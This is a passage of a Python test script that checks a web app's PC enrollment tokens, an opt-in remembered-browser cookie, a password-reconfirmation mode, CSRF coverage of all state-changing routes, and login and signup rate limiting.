check(r.headers["location"] == f"/start/{H4}/org", "a mistake there leads back to the organization's page")
r = G.post("/signup", data={**org, "password": "password-START4", "csrf": csrf(G, f"/start/{H4}/org")}, follow_redirects=False)
check(r.headers["location"] == f"/start/{H4}" and "2 台目からは" in G.get(f"/start/{H4}").text and _ready(H4).json() == {"ready": "1"}, "registered: this PC is the first one, and the page says how to add more")
r = _try(S4, share="1", terms="2026-12-30")
with SessionLocal() as s:
    a = s.get(Agent, r.json()["agent_id"])
    tn = s.get(Tenant, a.tenant_id)
    check(tn.name == "新しい団体" and tn.solo == 0 and tn.share_at is None, "in an organization \"help\" is not decided by a PC")

# whose it is, who may, and how long
S5, H5 = _secret(5)
W.post(f"/start/{H5}", data={"csrf": csrf(W, f"/start/{H5}")})
G.post(f"/start/{H5}", data={"csrf": csrf(G, "/settings?s=me")})
check(_tok(H5).tenant_id == st_tid and "このページは使えません" in G.get(f"/start/{H5}").text, "a PC that somebody took is not taken by somebody else")
db_set(EnrollmentToken, [EnrollmentToken.token_hash == H5], expires_at=utcnow() - dt.timedelta(minutes=1))
check(_ready(H5).json() == {"ready": "0"} and _try(S5).status_code == 401 and "このページは使えません" in W.get(f"/start/{H5}").text, "after its time it is no good")
S6, H6 = _secret(6)
db_set(User, [User.email == "new@start.example"], role="viewer")
G.post(f"/start/{H6}", data={"csrf": csrf(G, "/settings?s=me")})
check(_tok(H6) is None and "登録できません" in G.get(f"/start/{H6}").text, "one who may only look adds no PC")
db_set(User, [User.email == "new@start.example"], role="owner")
L2 = TestClient(app)
page = L2.get(f"/start/{H6}").text
r = L2.post("/login", data={"email": "hana@start.example", "password": "password-START1", "csrf": csrf(L2, "/login")}, follow_redirects=False)
check(r.headers["location"] == f"/start/{H6}", "\"already registered? log in\" comes back to the page")
check(TestClient(app).get("/start/abc").status_code == 404 and TestClient(app).get(f"/start/{H6.upper()}").status_code == 404
      and _ready("z" * 64).json() == {"ready": "0"} and _ready("a").status_code == 422, "what is no such address is none")
with SessionLocal() as s:
    typed = s.query(EnrollmentToken).filter(EnrollmentToken.max_uses != 1, EnrollmentToken.revoked == 0).first() or s.query(EnrollmentToken).filter(EnrollmentToken.max_uses != 1).first()
check(_ready(typed.token_hash).json() == {"ready": "0"}, "the question answers nothing about the codes administrators make")
check('name="use" value="org" checked' in TestClient(app).get("/signup").text and 'name="start"' not in TestClient(app).get("/signup").text, "the general page for registering is as it was")
settings.support_chat = False
ratelimit._buckets.clear()

# --- the console opens by itself on a browser its person chose, to look at (app/keep.py) ---
from app import keep
from app.models import EnrollmentToken, Signin
ratelimit._buckets.clear()
K = TestClient(app, headers={"user-agent": "Mozilla/5.0 (Windows NT 10.0) Chrome/140.0 Safari/537.36 Edg/140.0"})
r = post(K, "/signup", "/signup", org="Hitori", email="keep@solo.test", password="password-K1", use="solo")
def kept():
    with SessionLocal() as s:
        uid = s.query(User.id).filter(User.email == "keep@solo.test").scalar()
        return s.query(Signin).filter(Signin.user_id == uid).all()
def without_login(c):
    """The same browser after the hours of a login are over: only what it keeps is left."""
    c.cookies.delete(settings.session_cookie)
    return c
page = K.get("/settings?s=me").text
check("管理画面を自動で開く" in page and "このブラウザでは自動で開きません" in page and not kept() and keep.COOKIE not in K.cookies,
      "one person's own account is offered to open the console by itself; nothing is on until they say so")
check("管理画面を自動で開く" not in A.get("/settings?s=me").text and post(A, "/settings/keep", "/settings?s=me").status_code == 303
      and keep.COOKIE not in A.cookies, "...an organization is not, and is refused")
r = post(K, "/settings/keep", "/settings?s=me")
raw = K.cookies.get(keep.COOKIE)
check(raw and len(kept()) == 1 and kept()[0].token_hash != raw and kept()[0].label == "Edge / Windows"
      and "httponly" in r.headers["set-cookie"].lower() and "samesite=lax" in r.headers["set-cookie"].lower(),
      "turned on: the cookie is for the server only, and the table holds its hash")
without_login(K)
r = K.get("/settings?s=plan", follow_redirects=False)
check(r.status_code == 200 and "見るだけの状態です" in r.text and 'href="/password"' in r.text, "without a login the page opens, and says it can only be looked at")

# every way in that is not a GET, found in the program itself: a new one is in this list without being written here
OPEN = {"/login", "/logout", "/signup", "/password", "/invite/{token}", "/stripe/webhook"}      # for who is not logged in
LOOK = {"/pcs/{agent_id}/view/live", "/pcs/{agent_id}/apps/live"}                                # only bring what is looked at
def ways(routes):
    for x in routes:
        if hasattr(x, "methods") and x.methods - {"GET", "HEAD"}:
            yield x.path, sorted(x.methods - {"GET", "HEAD"})[0]
        elif not hasattr(x, "methods"):
            inner = getattr(x, "original_router", None) or getattr(x, "router", None)
            yield from ways(getattr(inner, "routes", ()) or ())
found = {(p, m) for p, m in ways(app.routes) if not p.startswith("/api/")}
passed = []
for p, m in sorted(found):
    if p in OPEN | LOOK:
        continue
    at = re.sub(r"\{pc\}", "a" * 64, p)
    at = re.sub(r"\{\w+\}", "1", at)
    r = K.request(m, at, data={"csrf": "x"}, follow_redirects=False)
    if not (r.status_code == 303 and r.headers["location"] == "/password"):
        passed.append((m, p, r.status_code))
check(len(found) > 50 and OPEN | LOOK <= {p for p, _ in found} and not passed, f"looking: every way to change something ({len(found)}) asks for the password {passed}")
check(all(K.post(re.sub(r"\{\w+\}", "1", p), data={"csrf": "x"}, follow_redirects=False).status_code == 403 for p in LOOK),
      "...what an open page of a PC asks for is let through to its own checks")
n_tok = lambda: [s.query(EnrollmentToken).count() for s in [SessionLocal()]][0]
before = n_tok()
K.get("/start/" + "b" * 64)
r = K.post("/start/" + "b" * 64, data={"csrf": csrf(K, "/settings?s=me")}, follow_redirects=False)
check(r.headers["location"] == "/password" and n_tok() == before, "...a PC is not put on the list either, which looks at the session itself")

# the password: from looking to the login of always, back on the page one was on
K.get("/settings?s=me")
r = post(K, "/password", "/password", password="wrong-password")
check(r.headers["location"] == "/password" and "パスワードが違います" in K.get("/password").text and "見るだけの状態です" in K.get("/settings?s=me").text, "a wrong password changes nothing")
r = post(K, "/password", "/password", password="password-K1")
page = K.get("/settings?s=me").text
check(r.headers["location"] == "/settings?s=me" and "変更できるようになりました" in page and "見るだけの状態です" not in page
      and post(K, "/settings/me", "/settings?s=me", name="Hitori").headers["location"] == "/settings?s=me" and "Hitori" in K.get("/settings?s=me").text,
      "the password: changes can be made, back on the page one was on")
check(K.get("/password", follow_redirects=False).status_code == 303 and TestClient(app).get("/password", follow_redirects=False).headers["location"] == "/login",
      "...who is logged in, or not known at all, is not asked there")
ratelimit._buckets.clear()
without_login(K)
t = csrf(K, "/password")
codes = [K.post("/password", data={"csrf": t, "password": "no"}, follow_redirects=False) and "試行" in K.get("/password").text for _ in range(12)]
check(not any(codes[:10]) and all(codes[10:]), "guessing the password is slowed down")
ratelimit._buckets.clear()

# when it ends
def copy_of(raw):
    c = TestClient(app); c.cookies.set(keep.COOKIE, raw); return c
def opens(c): return c.get("/settings", follow_redirects=False).status_code == 200
check(opens(copy_of(raw)) and not opens(copy_of(raw + "x")) and not opens(copy_of("")), "only that number opens it")
with SessionLocal() as s:
    s.query(Signin).update({Signin.expires_at: utcnow() - dt.timedelta(seconds=1)}); s.commit()
check(not opens(copy_of(raw)), "...for 30 days from the day it was turned on")
def on_again():
    post(K, "/login", "/login", email="keep@solo.test", password="password-K1")
    post(K, "/settings/keep", "/settings?s=me")
    return K.cookies.get(keep.COOKIE)
raw = on_again()
check(len(kept()) == 1 and opens(copy_of(raw)) and (kept()[0].expires_at - utcnow()).days in (29, 30), "...what is over is not kept")
r = post(K, f"/settings/keep/{kept()[0].id}/off", "/settings?s=me")
check(not kept() and not opens(copy_of(raw)), "taken off the list, a copy of the cookie is worth nothing at once")
raw = on_again()
post(K, "/logout", "/settings?s=me")
check(not opens(copy_of(raw)) and not K.cookies.get(keep.COOKIE) and not opens(K), "logging out ends it for that browser")
raw = on_again()
check(post(A, f"/settings/keep/{kept()[0].id}/off", "/settings?s=me").status_code == 303 and opens(copy_of(raw)), "nobody takes another person's browser off the list")
post(K, "/settings/use", "/settings?s=staff", use="org")
check(not kept() and not opens(copy_of(raw)), "an account that becomes an organization's: every browser ends")
post(K, "/settings/use", "/settings?s=staff", use="solo")
check(not opens(copy_of(raw)), "...and does not come back with the way of using")
raw = on_again()
with SessionLocal() as s:
    s.query(User).filter(User.email == "keep@solo.test").update({User.disabled: 1}); s.commit()
check(not opens(copy_of(raw)), "nor for a person who was switched off")
with SessionLocal() as s:
    s.query(User).filter(User.email == "keep@solo.test").update({User.disabled: 0}); s.commit()
without_login(K)
post(K, "/login", "/login", email="int@acme.test", password="password-I1")
check(not K.cookies.get(keep.COOKIE) and not kept(), "somebody else logs in on that browser: it is not kept for the first one")

# after logging in: asked once, and the whole address is where one comes back to
ratelimit._buckets.clear()
K2 = TestClient(app)
K2.get("/settings?s=plan")
r = post(K2, "/login", "/login", email="keep@solo.test", password="password-K1")
check(r.headers["location"] == "/settings?s=plan", "logging in leads to the page that was asked for, with what follows its ?")
check('action="/settings/keep"' in K2.get("/alerts").text and 'action="/settings/keep"' not in K2.get("/alerts").text, "...and one person's own account is asked once whether to open by itself")
I.get("/lang/ja")
ratelimit._buckets.clear()
I4 = TestClient(app)
post(I4, "/login", "/login", email="int@acme.test", password="password-I1")
check('action="/settings/keep"' not in I4.get("/alerts").text, "...an organization is not asked")
I.get("/lang/ko")

# --- wrong passwords are counted for the account too, wherever they come from (app/known_browser.py) ---
from app import known_browser, security
ratelimit._buckets.clear()
HOME = TestClient(app)
post(HOME, "/login", "/login", email="keep@solo.test", password="password-K1")
without_login(HOME)
_mark = HOME.cookies.get(known_browser.COOKIE)
def tries(n, email, c=None, pw="wrong-password"):
    """What the page says after n tries, each from another address (the count by address never stops them)."""
    c = c or TestClient(app)
    for _ in range(n):
        for k in [k for k in ratelimit._buckets if k.startswith("login:")]:
            ratelimit.clear(k)
        r = post(c, "/login", "/login", email=email, password=pw)
    return "in" if r.headers["location"] != "/login" else "stopped" if "試行が多すぎます" in c.get("/login").text else "wrong"
check(tries(20, "keep@solo.test") == "wrong" and tries(1, "keep@solo.test") == "stopped"
      and tries(1, "KEEP@solo.test ", pw="password-K1") == "stopped", "20 wrong passwords for one account stop the next ones, from anywhere, the right one too")
check(tries(1, "a@acme.test", pw="password-A1") == "in", "...of that account only")
check(tries(1, "keep@solo.test", HOME, "password-K1") == "in", "...the browser its person always uses still gets in")
check(tries(21, "keep@solo.test", without_login(HOME)) == "stopped", "...though that one is counted too")
check(tries(20, "nobody@solo.test") == "wrong" and tries(1, "nobody@solo.test") == "stopped", "an address nobody registered is stopped at the same count, so it says nothing")
ratelimit._buckets.clear()
tries(20, "keep@solo.test")
_bad = TestClient(app)
_bad.cookies.set(known_browser.COOKIE, _mark.split(".")[0] + "." + "0" * 64)
check(tries(1, "keep@solo.test", _bad, "password-K1") == "stopped", "a made-up mark is none")
_else = TestClient(app)
_else.cookies.set(known_browser.COOKIE, _mark)
tries(20, "a@acme.test")
check(tries(1, "a@acme.test", _else, "password-A1") == "stopped", "nor is the mark of another person")
_only = TestClient(app)
_only.cookies.set(known_browser.COOKIE, _mark)
check(_only.get("/alerts", follow_redirects=False).headers["location"] == "/login" and tries(1, "keep@solo.test", _only) == "wrong", "the mark lets nobody in by itself")
ratelimit._buckets.clear()
check([tries(19, "keep@solo.test"), tries(1, "keep@solo.test", pw="password-K1"), tries(20, "keep@solo.test")] == ["wrong", "in", "wrong"], "the right password starts the count anew")

class _Spy:
    n = 0
    def verify(self, *a):
        _Spy.n += 1
        return _real.verify(*a)
_real, security._ph = security._ph, _Spy()
tries(1, "nobody-at-all@solo.test")
security._ph = _real
check(_Spy.n == 1 and not security.verify_login(None, "x") and not security.verify_login("", "x"), "a password is checked for an address nobody registered too, so the answer takes as long")

ratelimit._buckets.clear()
_su = TestClient(app)
_said = [post(_su, "/signup", "/signup", org="X", email="a@acme.test", password="long-enough-pw-1").headers["location"] for _ in range(30)]
_page = _su.get("/signup").text
check(_said == ["/signup"] * 30 and "すでに登録されています" in _page and "試行が多すぎます" not in _page, "registering: 30 tries an hour from one address")
r = post(_su, "/signup", "/signup", org="X", email="fresh@limit.test", password="long-enough-pw-1")
with SessionLocal() as s:
    check(r.headers["location"] == "/signup" and "試行が多すぎます" in _su.get("/signup").text
          and not s.query(User).filter(User.email == "fresh@limit.test").count(), "...and then it waits")

# the counters do not pile up
ratelimit._buckets.clear()
for i in range(50):
    ratelimit.allow(f"gone:{i}", 1, -1)
ratelimit.allow("stays", 1, 3600)
ratelimit._next_sweep = 0.0
ratelimit.allow("now", 1, 3600)
check(set(ratelimit._buckets) == {"stays", "now"} and not ratelimit.allow("stays", 1, 3600), "counters whose time is over are dropped; the others go on counting")
ratelimit._buckets.clear()

if failed:
    raise SystemExit(f"\n{len(failed)} CHECKS FAILED ({ok} passed)")
print(f"\nALL {ok} CHECKS PASSED")
